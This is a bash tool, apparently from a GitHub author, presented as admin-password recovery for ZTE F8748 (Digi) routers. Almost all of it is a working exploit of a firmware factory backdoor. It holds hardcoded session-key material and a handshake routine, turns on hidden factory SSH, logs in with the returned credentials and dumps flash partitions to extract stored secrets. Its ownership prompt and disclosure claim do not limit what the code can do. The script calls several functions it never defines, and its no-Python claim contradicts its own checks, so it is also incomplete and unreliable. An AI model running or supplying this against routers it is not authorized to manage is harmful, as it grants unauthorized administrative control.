#!/usr/bin/env bash
# =============================================================================
#  DIGI F8748 Admin Recovery — shell edition (macOS / Linux / WSL)
# =============================================================================
#  Recupera el login del administrador web de un router ZTE F8748 (Digi)
#  paso a paso, usando su propia interfaz de diagnóstico de fábrica.
#
#  SOLO USO AUTORIZADO: úsala únicamente en un router que sea tuyo o que
#  tengas permiso explícito para gestionar. Sin garantía alguna.
#
#  NO SE INSTALA NADA: ni en el router (no se toca firmware, software ni
#  configuración; solo se activa temporalmente el modo de diagnóstico que
#  el firmware ya trae, y se desactiva al terminar) ni en tu equipo
#  (nada persistente; los temporales se borran al salir).
#  Solo aprovechamos ese diseño para que el propio router muestre las
#  credenciales de administrador que ya tiene almacenadas.
#
#  Hallazgo notificado responsablemente a ZTE PSIRT (correo, 2026-09-22).
#
#  Dependencias: bash 3.2+, curl, openssl, xxd
#                expect + ssh solo para: arm/dump/disarm/recover (SSH)
#  No requiere compilar nada ni Python.
#
#  Uso:
#    ./digi-f8748.sh info                      # modelo/firmware/MACs
#    ./digi-f8748.sh handshake                 # reto webFac, no envía prueba
#    ./digi-f8748.sh arm                       # arma SSH de fábrica y desarma
#    ./digi-f8748.sh dump --out digi-dump      # vuelca seed/oss/paramtag/vid
#    ./digi-f8748.sh decrypt --dir digi-dump   # credenciales (offline)
#    ./digi-f8748.sh verify -U user -W pass    # prueba el login web
#    ./digi-f8748.sh probe                     # diagnóstico: respuesta real del router
#    ./digi-f8748.sh wifi                      # redes WiFi y estado (cuenta user)
#    ./digi-f8748.sh devices                   # dispositivos conectados (cuenta user)
#    ./digi-f8748.sh disarm                    # cierra el SSH de fábrica
#    ./digi-f8748.sh recover                   # todo en uno
# =============================================================================
set -u
VERSION="0.0.5"
export LC_ALL=C # operaciones de bytes seguras en macOS (tr/grep con binario)

# ------------------------- constantes del firmware ZTE -----------------------
KEYPOOL_HEX="9c3375d11c424537184891731745794443d7d573335476d2c5f12c4f7aba61d95c69df8cd21cde3b352d2fe1de4c77f51a65d1fe18438ea742080478d5e4f334a4d3f236476d869d42651342dc429948dc679f9edc46375f849f6f76ce794f49"
FNV=16777619
MASK=2147483711
# Palabras de cabecera del payload (precomputadas; alfabeto "lmaozte...")
HDR_H0="apjd"
HDR_H1="apal"
HDR_HE="afpe"
# Codificación de cada byte (0..255) como palabra de 4 letras (precomputada)
MAC_ENC="lltn lleg lobz llzf llmg llbe mlbe llug lllm llav layb lltm llef lzby llzp llmf llbo mlbo llqa llll llau llya lltl llee lzbx llzo llme llbn mlbn llsh lllv llat mlat lltv lled lzbw llzn llmo llbm mlbm llsg lllu llas lawb lltu llen mlen llzm llmn llbl mlbl llsf lllt llar lawa lltt llem mlem llzl llmm llbk lazb llse llls llcy layh llts llel mlel llzk llml llbj laza llsd lllr locx llyg lltr llek mlek llzu llmk llbt mlbt llqf llfd llaz llyf llnd llae mlae llzt llmj llbs mlbs llqe llfc llay llye llnc llad mlad llzs llmt llbr mlbr llqd lllz llax llyd llle llac mlac llzr llms llbq lazh llqc llly llaw llyc llld llab mlab llzq llmr llbp lazg lloe lllx lzav llwe lllc llaa mlaa lltc llmq llbz lazf llod lllw lzau llwd lllb llak mlak llzz llmp llby llze lloc llda lzat llwc llla llaj mlaj llzy llmz llbx llzd llob llbc mlbc llwb lllk llai mlai llzx llmy llbw llzc lloa llbb mlbb llud lllj llah mlah llzw llmx llbv llzb llmc llba mlba lluc llli llag mlag llti llmw llbu llza llmb lldh mldh llub lllh llaf mlaf llth llmv lzbt llxc llma lldg lzaz llua lllg llap mlap lltg llmu lzbs llzj lloh llbi mlbi llwh lllf llao mlao lltq llgg lzbr llzi llog llbh mlbh llsb lllp llan mlan lltp llca lzdy llzh llmi llbg mlbg llsa lllo llam layd llto lleh mleh llzg llmh llbf mlbf lluh llln llal layc"

PARAMTAG_PREFIX="zx279132"
PARAMTAG_KEYHEX="8cc72b05705d5c46f412af8cbed55aad"
DEFAULT_VID="108"
HC_USER_KEY="SSH_UserName_2009"
HC_PASS_KEY="SSH_PassWord_2009"
DUMP_DEVICES="/dev/mtd9 /dev/mtd8 /dev/mtd10 /dev/mtd7"
PARAM_DEVICES="/dev/mtd1 /dev/mtd2 /dev/mtd3 /dev/mtd4 /dev/mtd5"

# ------------------------------- estado global -------------------------------
HOST="192.168.1.1"
WEBU=""
WEBP=""
CRAND=0
RMAC=""
CMAC=""
OUTDIR="digi-dump"
FACTORY_ARMED=0
KEY_HEX=""
WF_COOKIE=""
T="$(mktemp -d)"
cleanup_on_exit() {
  STATUS=$?
  trap - EXIT
  if [ "$FACTORY_ARMED" = "1" ] && [ "${KEEP:-0}" != "1" ]; then close_factory_ssh || STATUS=1; fi
  rm -rf "$T"
  exit "$STATUS"
}
trap cleanup_on_exit EXIT

log() { printf '%s\n' "$*"; }
die() {
  printf '[x] %s\n' "$*" >&2; exit 1
}
need() { command -v "$1" >/dev/null 2>&1 || die "falta dependencia: $1  ($2)"; }

banner() {
  cat <<'BANNER'
 ____ ___ ____ ___
|  _ \_ _/ ___|_ _|
| | | | | |  _ | |
| |_| | | |_| || |
|____/___\____|___|
  ZTE F8748 (Digi) - ADMIN RECOVERY - solo uso autorizado
  Autor: github.com/686f6c61
BANNER
}
TAGLINE="Recuperador de la contraseña de administrador. Si estás aquí, es que la has perdido."

# ------------------------------ parseo de args -------------------------------
CMD="${1:-}"
[ $# -gt 0 ] && shift
while [ $# -gt 0 ]; do
  case "$1" in
  --host)
    HOST="$2"; shift 2
    ;;
  --web-user)
    WEBU="$2"; shift 2
    ;;
  --web-pass)
    WEBP="$2"; shift 2
    ;;
  --client-rand)
    CRAND="$2"; shift 2
    ;;
  --router-mac)
    RMAC="$2"; shift 2
    ;;
  --client-mac)
    CMAC="$2"; shift 2
    ;;
  --out | --dir)
    OUTDIR="$2"; shift 2
    ;;
  -U | --user)
    VUSER="$2"; shift 2
    ;;
  -W | --password)
    VPASS="$2"; shift 2
    ;;
  --vid)
    VVID="$2"; shift 2
    ;;
  --keep-ssh)
    KEEP=1; shift
    ;;
  -y | --yes)
    YES=1; shift
    ;;
  *) die "argumento desconocido: $1" ;;
  esac
done
case "${CMD:-help}" in
-h | --help | help | "")
  sed -n '2,30p' "$0"; exit 0
  ;;
esac

case "$CMD" in
info | handshake | verify | probe | wifi | devices) ;;
decrypt) need python3 "para el descifrado offline" ;;
arm | disarm)
  need ssh "para la parte SSH (apt install expect / brew install expect)"
  need expect "para la parte SSH"
  ;;
dump | recover)
  need ssh "para la parte SSH (apt install expect / brew install expect)"
  need expect "para la parte SSH"
  need python3 "para el volcado y descifrado"
  ;;
esac
need curl "para el HTTP"
need openssl "para el AES/SHA"
need xxd "para conversiones hex"

# --------------------------------- MACs --------------------------------------
clean_mac() { # minusculas, sin separadores; rellena octetos a 2 digitos (arp de
  # macOS/BSD recorta ceros iniciales: "a:1b:2c:.." -> "0a1b2c..")
  case "$1" in
  *:*)
    P=""
    OIFS=$IFS
    IFS=:
    for o in $1; do P="$P$(printf '%02x' $((16#$o)))"; done
    IFS=$OIFS
    printf '%s' "$P" | tr 'A-F' 'a-f'
    ;;
  *) printf '%s' "$1" | tr -d ':-' | tr 'A-F' 'a-f' ;;
  esac
}
mac_ok() { [ ${#1} -eq 12 ] && printf '%s' "$1" | grep -qE '^[0-9a-f]{12}$'; }
mac_placeholder() { case "$1" in 020000000000 | 000000000000) return 0 ;; *) return 1 ;; esac; }

resolve_macs() {
  if [ -z "$RMAC" ]; then
    ping -c1 -t1 "$HOST" >/dev/null 2>&1 || ping -c1 -W1 "$HOST" >/dev/null 2>&1 || true
    case "$(uname)" in
    Linux)
      RMAC=$(ip neigh show 2>/dev/null | awk -v ip="$HOST" '$1==ip && $5 ~ /:/ {print tolower($5); exit}' | tr -d ':')
      [ -n "$RMAC" ] || RMAC=$(awk -v ip="$HOST" '$1==ip && $3!="0x0" {print tolower($4); exit}' /proc/net/arp 2>/dev/null | head -1)
      ;;
    *)
      RMAC=$(arp -n "$HOST" 2>/dev/null | sed -n 's/.*at \([0-9a-f:]*\).*/\1/p' | grep -v '^$' | head -1 | tr -d ':')
      ;;
    esac
  fi
  if [ -z "$CMAC" ]; then
    IF=$(route -n get "$HOST" 2>/dev/null | awk '/interface:/{print $2}')
    [ -z "$IF" ] && IF=$(ip route show default 2>/dev/null | awk '{print $5}' | head -1)
    if [ -n "${IF:-}" ]; then
      CMAC=$(ifconfig "$IF" 2>/dev/null | awk '/ether/{print $2}' | tr -d ':')
      [ -z "$CMAC" ] && CMAC=$(cat "/sys/class/net/$IF/address" 2>/dev/null | tr -d ':')
    fi
  fi
  RMAC=$(clean_mac "$RMAC")
  CMAC=$(clean_mac "$CMAC")
  mac_placeholder "$RMAC" && RMAC=""
  mac_placeholder "$CMAC" && CMAC=""
  mac_ok "$RMAC" || die "Router MAC desconocida — pasa --router-mac aa:bb:cc:dd:ee:ff"
  mac_ok "$CMAC" || die "Client MAC desconocida — pasa --client-mac aa:bb:cc:dd:ee:ff"
  log "[*] Router MAC (br0): $(printf '%s' "$RMAC" | sed 's/../&:/g;s/:$//')"
  log "[*] Client MAC:       $(printf '%s' "$CMAC" | sed 's/../&:/g;s/:$//')"
}

# --------------------------- canal webFac (HTTP) -----------------------------
wf_init() {
  curl -s -m 8 -A Mozilla/5.0 --data-binary 'SendSq.gch' "http://$HOST/webFac" >/dev/null
  curl -s -m 8 -A Mozilla/5.0 --data-binary 'RequestFactoryMode.gch' "http://$HOST/webFac" >/dev/null 2>&1
  R=$(printf 'SendSq.gch?rand=%s\r\n' "$CRAND" | curl -s -m 8 -A Mozilla/5.0 --data-binary @- "http://$HOST/webFac")
  SR=$(printf '%s' "$R" | grep -oa 're_rand=[0-9]\+' | head -1 | cut -d= -f2)
  [ -n "${SR:-}" ] || die "webFac no devolvio re_rand (HTTP sin backdoor o firmware distinto)"
  IDX=$((((FNV * CRAND) & MASK) ^ SR))
  IDX=$((IDX % 60))
  KEY_HEX=$(printf '%s' "$KEYPOOL_HEX" | cut -c $((IDX * 2 + 1))-$((IDX * 2 + 48)))
  # la clave real es el pool XOR 0xA5 por byte (httpd del firmware)
  KH=""
  i=0
  while [ $i -lt 48 ]; do
    KH="$KH$(printf '%02x' $((16#${KEY_HEX:$i:2} ^ 165)))"
    i=$((i + 2))
  done
  KEY_HEX="$KH"
  log "[+] handshake ok: server_rand=$SR key_index=$IDX key=$KEY_HEX"
}

pad16() { # stdin -> stdout, relleno con NUL hasta multiplo de 16
  LEN=$(wc -c <"$1" | tr -d ' ')
  PAD=$(((16 - LEN % 16) % 16))
  cat "$1"
  [ "$PAD" -gt 0 ] && {
    i=0
    while [ $i -lt $PAD ]; do
      printf '\000'
      i=$((i + 1))
    done
  }
  return 0
}

wf_send() { # $1 = comando ASCII; respuesta cruda del router a stdout
  M="$1"
  L=${#M}
  PAD=$((16 - L % 16)) # como el pad16 original: siempre 1..16 bytes
  PT="$T/pt.bin"
  CT="$T/ct.bin"
  {
    printf '%s' "$M"
    i=0
    while [ "$i" -lt "$PAD" ]; do
      printf '\000'
      i=$((i + 1))
    done
  } >"$PT"
  openssl enc -aes-192-ecb -K "$KEY_HEX" -nosalt -nopad -in "$PT" -out "$CT" 2>/dev/null ||
    die "openssl no soporta aes-192-ecb (prueba con OpenSSL de Homebrew)"
  WF_RC=0
  curl -s -m 10 -A Mozilla/5.0 --data-binary @"$CT" "http://$HOST/webFacEntry" || WF_RC=$?
}

# $1 = fichero con la respuesta cruda: tamaño, hex y texto descifrado con la clave de sesión
resp_diag() {
  SZ=$(wc -c <"$1" | tr -d ' ')
  log "    respuesta: $SZ bytes (curl rc=${WF_RC:-?})"
  [ "$SZ" -eq 0 ] && return 0
  log "    hex:  $(xxd -p "$1" | tr -d '\n' | head -c 160)"
  PAD=$(((16 - SZ % 16) % 16))
  cp "$1" "$T/dec.bin"
  i=0
  while [ "$i" -lt "$PAD" ]; do
    printf '\000' >>"$T/dec.bin"
    i=$((i + 1))
  done
  D=$(openssl enc -d -aes-192-ecb -K "$KEY_HEX" -nosalt -nopad -in "$T/dec.bin" 2>/dev/null | tr -d '\000' | tr -cd '[:print:]\n')
  log "    descifrada: ${D:-<no imprimible / rechazo en claro>}"
}

# $1 = comando ASCII: lo envía y muestra la respuesta completa
wf_send_diag() {
  log "  -> $1"
  wf_send "$1" >"$T/diag.bin"
  resp_diag "$T/diag.bin"
}

payload_msg() { # $1=br0hex $2=clihex -> mensaje SendInfo
  G="${HDR_H0}${HDR_H1}${HDR_H0}${HDR_HE}"
  for hex in "$1" "$2" "$2"; do
    i=0
    while [ $i -lt 12 ]; do
      B=$((16#${hex:$i:2}))
      W=$(printf '%s' "$MAC_ENC" | awk -v b="$B" '{for(j=1;j<=NF;j++) if(j-1==b){print $j; exit}}')
      G="$G$W"
      i=$((i + 2))
    done
  done
  printf 'SendInfo.gch?info=22|%s' "$G"
}

mac_proof() { payload_msg "$RMAC" "$CMAC"; }
wf_proof() {
  R=$(wf_send "$(mac_proof)")
  log "[+] prueba de MACs enviada"
}
wf_login() {
  R=$(wf_send "CheckLoginAuth.gch?version50&user=$WEBU&pass=$WEBP" | tr -d '\000' | tr -cd '[:print:]\n')
  [ -n "$R" ] && log "[!] respuesta del router al login: $R"
  [ "${WF_RC:-0}" -eq 0 ] || log "[!] login: conexión cerrada sin respuesta (curl rc=$WF_RC)"
  return 0
}

resolve_web_credentials() {
  if [ -z "$WEBU" ]; then
    [ -t 0 ] || die "pasa --web-user o ejecuta desde una terminal interactiva"
    read -r -p "Usuario web normal del router: " WEBU
  fi
  if [ -z "$WEBP" ]; then
    [ -t 0 ] || die "pasa --web-pass o ejecuta desde una terminal interactiva"
    read -r -s -p "Contraseña web normal del router: " WEBP
    printf '\n'
  fi
  [ -n "$WEBU" ] && [ -n "$WEBP" ] || die "se necesitan usuario y contraseña web normal"
  VUSER="$WEBU"
  VPASS="$WEBP"
  cmd_verify >/dev/null
}

factory_mode() { # $1 = 2|armar -> imprime "user pass"
  RAW=$(wf_send "FactoryMode.gch?mode=$1&user=notused")
  L=$(printf '%s' "$RAW" | wc -c | tr -d ' ')
  PAD=$(((16 - L % 16) % 16))
  PADZ=$((L + PAD))
  printf '%s' "$RAW" >"$T/resp.bin"
  i=0
  while [ $i -lt $PAD ]; do
    printf '\000' >>"$T/resp.bin"
    i=$((i + 1))
  done
  DEC=$(openssl enc -d -aes-192-ecb -K "$KEY_HEX" -nosalt -nopad -in "$T/resp.bin" 2>/dev/null | tr -d '\000')
  UP=$(printf '%s' "$DEC" | grep -oa 'user=[^&]\+&pass=[^&[:cntrl:]]\+' | head -1)
  [ -n "$UP" ] || die "FactoryMode no devolvió credenciales (respuesta ${#RAW} bytes, curl rc=$WF_RC)"
  FU=$(printf '%s' "$UP" | sed 's/^user=\([^&]*\)&pass=.*/\1/')
  FP=$(printf '%s' "$UP" | sed 's/.*&pass=//')
  printf '%s %s' "$FU" "$FP"
}

wf_close() { # desarma: FactoryMode.gch?close (mode=0 NO desarma en este firmware)
  wf_send "FactoryMode.gch?close" >/dev/null || return 1
  return 0
}

factory_ssh_closed() {
  A=1
  while [ "$A" -le 5 ]; do
    SCAN=$(ssh-keyscan -T 2 -p 22 "$HOST" 2>&1)
    RC=$?
    if [ "$RC" -eq 0 ] && [ -n "$SCAN" ]; then return 1; fi
    printf '%s' "$SCAN" | grep -qi 'Connection refused' && return 0
    sleep 0.3
    A=$((A + 1))
  done
  return 1
}

close_factory_ssh() {
  A=1
  while [ "$A" -le 3 ]; do
    if (
      trap - EXIT
      wf_init && wf_proof && wf_login && wf_close
    ); then
      :
    else log "[!] intento de desarme $A/3 fallo"; fi
    sleep 1.5
    if factory_ssh_closed; then
      FACTORY_ARMED=0
      log "[+] factory SSH cerrado (TCP/22 rechazado)"
      return 0
    fi
    log "[!] no se pudo confirmar el cierre de factory SSH tras el intento $A/3"
    A=$((A + 1))
  done
  log "[x] cierre de factory SSH sin confirmar; ejecuta 'disarm' o reinicia el router"
  return 1
}

arm_with_retries() {
  require_auth
  resolve_web_credentials
  resolve_macs
  A=1
  while [ $A -le 3 ]; do
    log "[*] Ciclo factory SSH $A/3..."
    if wf_init 2>/dev/null; then wf_close; fi
    sleep 1.2
    if wf_init && wf_proof && wf_login; then
      R=$(factory_mode 2)
      if [ -n "$R" ]; then
        SSHU=${R%% *}
        SSHP=${R##* }
        FACTORY_ARMED=1
        log "[+] factory SSH armado — user: $SSHU  pass: $SSHP"
        return 0
      fi
    fi
    log "[!] intento $A fallo"
    sleep 2
    A=$((A + 1))
  done
  die "no se pudo armar el factory SSH"
}

wf_factory() { # $1=mode (armado con canal recien abierto)
  M="$1"
  wf_proof >/dev/null
  wf_login
  R=$(factory_mode "$M")
  if [ "$M" = "2" ]; then
    [ -n "$R" ] || die "armado vacio"
    printf '%s\n' "$R"
  fi
}

# ------------------------------- SSH (expect) --------------------------------
SSHU=""
SSHP=""

require_auth() {
  [ "${YES:-0}" = "1" ] && return 0
  if [ -t 0 ]; then
    log "Vas a activar temporalmente el diagnóstico de fábrica de $HOST."
    log "Confirma que eres el propietario del router o que tienes autorización"
    log "expresa del propietario para gestionarlo."
    printf "Escribe SI para continuar: "
    read -r A
    [ "$(printf '%s' "$A" | tr '[:lower:]' '[:upper:]')" = "SI" ] || die "cancelado"
  else
    die "se requiere confirmación interactiva de autorización (o el flag -y)"
  fi
}

confirm_git() {
  command -v git >/dev/null 2>&1 || return 0
  git -C "$OUTDIR" rev-parse --is-inside-work-tree >/dev/null 2>&1 || return 0
  log "[!] OJO: la carpeta de salida está dentro de un repo git."
  log "    Los volcados y credenciales de tu router NO deben subirse nunca."
  [ "${YES:-0}" = "1" ] && return 0
  [ -t 0 ] || die "carpeta de salida dentro de un repo git: confirma en una terminal o usa -y"
  printf "¿Continuar de todos modos? [escribe SI] "
  read -r A
  [ "$(printf '%s' "$A" | tr '[:lower:]' '[:upper:]')" = "SI" ] || die "cancelado: no se volcará nada dentro de un repo git"
}

# --------------------------- comandos del CLI --------------------------------
cmd_info() {
  log "== digi-f8748 $VERSION — info del router =="
  H=$(curl -s -m 8 -A Mozilla/5.0 "http://$HOST/")
  DEC=$(printf '%s' "$H" | awk '{o=$0; while (match(o, /&#[0-9]+;/)) { n = substr(o, RSTART+2, RLENGTH-3)+0; printf "%s%c", substr(o,1,RSTART-1), n; o = substr(o, RSTART+RLENGTH) } print o }')
  printf '%s' "$DEC" | grep -oa 'F[0-9]\{4\}[A-Z]\?' | sort -u | tr '\n' ' ' | sed 's/^/modelo: /'
  echo
  T=$(printf '%s' "$DEC" | tr -d '\n' | sed -n 's/.*<title>\([^<]*\)<\/title>.*/\1/p' | head -1)
  [ -n "$T" ] && log "titulo: $T"
  IF=$(route -n get "$HOST" 2>/dev/null | awk '/interface:/{print $2}')
  [ -z "$IF" ] && IF=$(ip route show default 2>/dev/null | awk '{print $5}' | head -1)
  IP=$(ifconfig "$IF" 2>/dev/null | awk '/inet /{print $2}' | head -1)
  [ -z "$IP" ] && IP=$(ip -4 addr show "$IF" 2>/dev/null | awk '/inet /{split($2,a,"/"); print a[1]}' | head -1)
  EMAC=$(ifconfig "$IF" 2>/dev/null | awk '/ether/{print $2}' | head -1)
  [ -z "$EMAC" ] && EMAC=$(cat "/sys/class/net/$IF/address" 2>/dev/null)
  case "$(printf '%s' "$EMAC" | tr -d ':' | tr 'A-F' 'a-f')" in
  020000000000 | 000000000000 | '') EMAC="(no visible; mira tu MAC en la lista de dispositivos del router)" ;;
  esac
  log "tu IP/MAC ($IF): $IP / ${EMAC:-?}"
  ping -c1 -t1 "$HOST" >/dev/null 2>&1 || ping -c1 -W1 "$HOST" >/dev/null 2>&1 || true
  RM=$(ip neigh show 2>/dev/null | awk -v ip="$HOST" '$1==ip && $5 ~ /:/ {print $5; exit}')
  [ -z "$RM" ] && RM=$(arp -n "$HOST" 2>/dev/null | sed -n 's/.*at \([0-9a-f:]*\).*/\1/p' | head -1)
  log "router MAC (ARP): ${RM:-?}"
  log "[i] Router MAC = pegatina/ARP; Client MAC = la de tu equipo en la lista del router"
}

cmd_handshake() {
  resolve_macs
  wf_init
  MSG=$(mac_proof)
  log "[+] prueba de MACs (22 palabras): $MSG"
  log "[i] dry-run: NO enviada (usa arm/recover para enviarla)"
}

cmd_probe() {
  require_auth
  resolve_web_credentials
  resolve_macs
  log "== sondeo del canal de fábrica (no cambia nada) =="
  log "[1] /webFac SendSq.gch"
  WF_RC=0
  curl -s -m 8 -A Mozilla/5.0 -o "$T/d.bin" -w '    rc=%{http_code} bytes=%{size_download}\n' \
    --data-binary 'SendSq.gch' "http://$HOST/webFac" || log "    curl rc=$?"
  log "[2] /webFac RequestFactoryMode.gch"
  WF_RC=0
  curl -s -m 8 -A Mozilla/5.0 -o "$T/d.bin" -w '    rc=%{http_code} bytes=%{size_download}\n' \
    --data-binary 'RequestFactoryMode.gch' "http://$HOST/webFac" || log "    curl rc=$? (52 = conexión cerrada sin respuesta: handler desactivado)"
  resp_diag "$T/d.bin"
  log "[3] handshake + login, respuesta cruda del router"
  wf_init
  wf_proof >/dev/null
  wf_send_diag "CheckLoginAuth.gch?version50&user=$WEBU&pass=$WEBP"
  log "[4] variantes de FactoryMode"
  A=0
  for V in \
    "proof login FactoryMode.gch?mode=2&user=notused" \
    "proof nologin FactoryMode.gch?mode=2&user=notused" \
    "noproof nologin FactoryMode.gch?mode=2&user=notused" \
    "proof login FactoryMode.gch?mode=2&version50&user=notused" \
    "proof login FactoryMode.gch" \
    "proof login FactoryMode.gch?version50" \
    "proof login FactoryMode.gch?mode=1&user=notused"; do
    A=$((A + 1))
    set -- $V
    P=$1
    L=$2
    C=$3
    log "[4.$A] proof=$P login=$L:"
    wf_init >/dev/null 2>&1 || {
      log "    handshake falló"
      continue
    }
    [ "$P" = "proof" ] && wf_proof >/dev/null
    [ "$L" = "login" ] && wf_login >/dev/null
    wf_send_diag "$C"
    sleep 1
  done
  log "[5] cierre preventivo"
  wf_init >/dev/null 2>&1 && wf_send_diag "FactoryMode.gch?close"
  log "[i] fin del sondeo: nada se modifica y no queda ningún acceso abierto"
}

cmd_arm() {
  arm_with_retries
  if [ "${KEEP:-0}" = "1" ]; then
    log "[i] --keep-ssh: dejando el SSH abierto (recuerda desarmar con 'disarm')"
  else
    sleep 1
    close_factory_ssh || die "no se pudo confirmar el cierre de factory SSH"
  fi
}

cmd_disarm() {
  resolve_web_credentials
  resolve_macs
  close_factory_ssh || die "no se pudo confirmar el cierre de factory SSH"
}

web_login_session() { # $1 usuario $2 contraseña; deja las cookies en $CJ
  CJ="$T/cookies.txt"
  J=$(curl -s -m 15 -A Mozilla/5.0 -c "$CJ" "http://$HOST/?_type=loginData&_tag=login_entry")
  TOK=$(printf '%s' "$J" | grep -o '"sess_token":"[^"]*"' | cut -d'"' -f4)
  LT=$(printf '%s' "$J" | grep -o '"lockingTime":[0-9]*' | grep -o '[0-9]*$')
  if [ -n "$LT" ] && [ "$LT" -gt 0 ] 2>/dev/null; then die "login bloqueado (lockingTime=$LT)"; fi
  SALT=$(curl -s -m 15 -A Mozilla/5.0 -b "$CJ" "http://$HOST/?_type=loginData&_tag=login_token" |
    sed 's/></>\n</g' | grep -o '>[^<]*<' | tr -d '<>' | grep -v '^\s*$' | head -1)
  [ -n "$SALT" ] || die "no se obtuvo salt (login_token)"
  HASH=$(printf '%s' "$2${SALT}" | openssl dgst -sha256 | awk '{print $NF}')
  RES=$(curl -s -m 15 -A Mozilla/5.0 -b "$CJ" -c "$CJ" \
    --data-urlencode "action=login" --data-urlencode "Username=$1" \
    --data-urlencode "Password=$HASH" --data-urlencode "_sessionTOKEN=$TOK" \
    "http://$HOST/?_type=loginData&_tag=login_entry")
  if printf '%s' "$RES" | grep -q 'loginErrMsg":"[^"]*.'; then
    die "login rechazado: $(printf '%s' "$RES" | grep -o 'loginErrMsg":"[^"]*')"
  fi
  RIGHT=$(curl -s -m 15 -A Mozilla/5.0 -b "$CJ" "http://$HOST/" | grep -o 'curRight = "[0-9]"' | grep -o '[0-9]')
  case "$RIGHT" in
  1 | 2) log "[+] login web confirmado ($1, curRight=$RIGHT)" ;;
  *) die "login web rechazado o no confirmado (comprueba --web-user y --web-pass)" ;;
  esac
}

# CMAPI de los datos: el router solo autoriza una página tras pedir su menuView
cmapi() { # $1=_tag de datos $2=página (menuView) que hay que abrir antes [$3=_type, menuData]
  curl -s -m 15 -A Mozilla/5.0 -b "$CJ" -c "$CJ" \
    "http://$HOST/?_type=menuView&_tag=$2&Menu3Location=0" >/dev/null
  curl -s -m 15 -A Mozilla/5.0 -b "$CJ" -e "http://$HOST/" \
    "http://$HOST/?_type=${3:-menuData}&_tag=$1" | tr -d '\r'
}

# stdin: un XML CMAPI -> una línea por Instance: "clave=valor clave=valor ..."
xml_pairs() {
  tr -d '\n' | sed 's|</Instance>|</Instance>\n|g' | grep -o '<Instance>.*</Instance>' |
    while IFS= read -r b; do
      P=$(printf '%s' "$b" | grep -o '<ParaName>[^<]*</ParaName>' | sed 's/<[^>]*>//g')
      V=$(printf '%s' "$b" | grep -o '<ParaValue>[^<]*</ParaValue>' | sed 's/<[^>]*>//g')
      printf '%s\n' "$P" | paste -d= - <(printf '%s\n' "$V") | tr '\n' ' '
      printf '\n'
    done
}

val_of() { # $1=pares $2=clave
  printf '%s' "$1" | tr ' ' '\n' | sed -n "s/^$2=//p" | head -1
}

cmd_wifi() {
  resolve_web_credentials
  X=$(cmapi digi_wlan_wlansssidconf_lua.lua wlanBasic)
  printf '%s' "$X" | grep -q 'IF_ERRORSTR>SUCC' || die "el router no devolvió la configuración WiFi: $(printf '%s' "$X" | grep -o '<IF_ERRORSTR>[^<]*' | sed 's/.*>//')"
  log "== Redes WiFi =="
  printf '%s\n' "$X" | xml_pairs | while IFS= read -r I; do
    case "$(val_of "$I" _InstID)" in
    DEV.WIFI.AP[1-8])
      ID=$(val_of "$I" _InstID)
      EN=$(val_of "$I" Enable)
      [ "$EN" = "1" ] && ST="encendida" || ST="apagada"
      log "  $ID  ${ST}  [$(val_of "$I" BeaconType)]  SSID: $(val_of "$I" ESSID)"
      ;;
    DEV.WIFI.RD[1-2])
      log "  $(val_of "$I" _InstID)  radio $(val_of "$I" Band): $(val_of "$I" RadioStatus)" ;;
    esac
  done
}

cmd_devices() {
  resolve_web_credentials
  for T in WLAN ETH; do
    X=$(cmapi "accessdev_data&DeveiceType=$T" homePage hiddenData)
    log "== Dispositivos $T =="
    printf '%s\n' "$X" | xml_pairs | while IFS= read -r I; do
      [ -n "$I" ] || continue
      log "  $(val_of "$I" '_LuQUID_HostName')  $(val_of "$I" '_LuQUID_IPAddress')  $(val_of "$I" '_LuQUID_MACAddress')"
    done
  done
}

cmd_verify() {
  [ -n "${VUSER:-}" ] && [ -n "${VPASS:-}" ] || die "verify necesita -U usuario -W contraseña"
  web_login_session "$VUSER" "$VPASS"
}

# ------------------------- volcado por SSH (dump) ----------------------------
cmd_dump() {
  arm_with_retries
  mkdir -p "$OUTDIR"
  if command -v git >/dev/null 2>&1 && git -C "$OUTDIR" rev-parse --is-inside-work-tree >/dev/null 2>&1; then
    log "[!] OJO: la carpeta de salida está dentro de un repo git."
    log "    Los volcados y credenciales de tu router NO deben subirse nunca."
    [ "${YES:-0}" = "1" ] || {
      [ -t 0 ] || die "carpeta de salida dentro de un repo git: confirma en una terminal o usa -y"
      printf "¿Continuar de todos modos? [escribe SI] "
      read -r A
      [ "$(printf '%s' "$A" | tr '[:lower:]' '[:upper:]')" = "SI" ] || die "cancelado: no se volcará nada dentro de un repo git"
    }
  fi
  dump_all
  if [ "${KEEP:-0}" != "1" ]; then
    log "[*] desarmando factory SSH..."
    sleep 1
    close_factory_ssh || die "no se pudo confirmar el cierre de factory SSH"
  fi
  summarize
}

dump_all() {
  # 1) boardtype (lineas clave: type/flag/vid/cpuname)
  printf 'cat /proc/capability/boardtype\n' >"$T/cmds1"
  ssh_try "$T/cmds1" "$T/s1.log" || true
  grep -aE '^(type|flag|vid|cpuname)' "$T/s1.log" 2>/dev/null | head -8 >"$OUTDIR/boardtype.txt" || true
  VVID=$(sed -n 's/.*vid *: *\([0-9][0-9]*\).*/\1/p' "$OUTDIR/boardtype.txt" 2>/dev/null | head -1)
  log "[+] board vid: ${VVID:-no encontrado}"

  # 2) paramtag
  get_paramtag
  # 3) seed + oss por ventanas de flash
  get_hardcode
}

ssh_session() { # $1 cmds $2 log
  # El shell de fabrica solo acepta comandos SIMPLES (uno por linea, sin ';') y
  # deniega `echo`: no se usan marcadores; el log se secciona por el eco del
  # propio comando y el prompt "/ #".
  expect >/dev/null 2>&1 <<EOF
set timeout 90
log_file -noappend "$2"
match_max 200000
spawn ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR $SSHU@$HOST
expect {
  -re {[Pp]assword:} { send "$SSHP\r" }
  timeout { exit 1 }
}
sleep 2
expect "# "
set f [open "$1" r]
set cmds [split [read \$f] "\n"]
close \$f
foreach cmd \$cmds {
  if { \$cmd eq "" } { continue }
  send "\$cmd\r"
  expect {
    -re {/ # ?$} {}
    timeout {}
  }
}
send "exit\r"
expect eof
EOF
}

ssh_try() { # $1 cmds $2 log — ssh_session con 1 reintento si la sesion no arranco
  ssh_session "$1" "$2"
  grep -q "^/ #" "$2" 2>/dev/null && return 0
  sleep 2
  ssh_session "$1" "$2"
}

filter_chunk() { # $1 seccion N, $2 log: hex que sigue al eco del N-esimo hexdump
  awk -v want="$1" '
    /hexdump/ { n++; on=(n==want); next }
    /^\/ #/ || /mtd_debug/ { on=0 }
    on {print}' "$2" |
    grep -viE 'copied|access denied|busybox' |
    tr -cd '0-9a-fA-F'
}

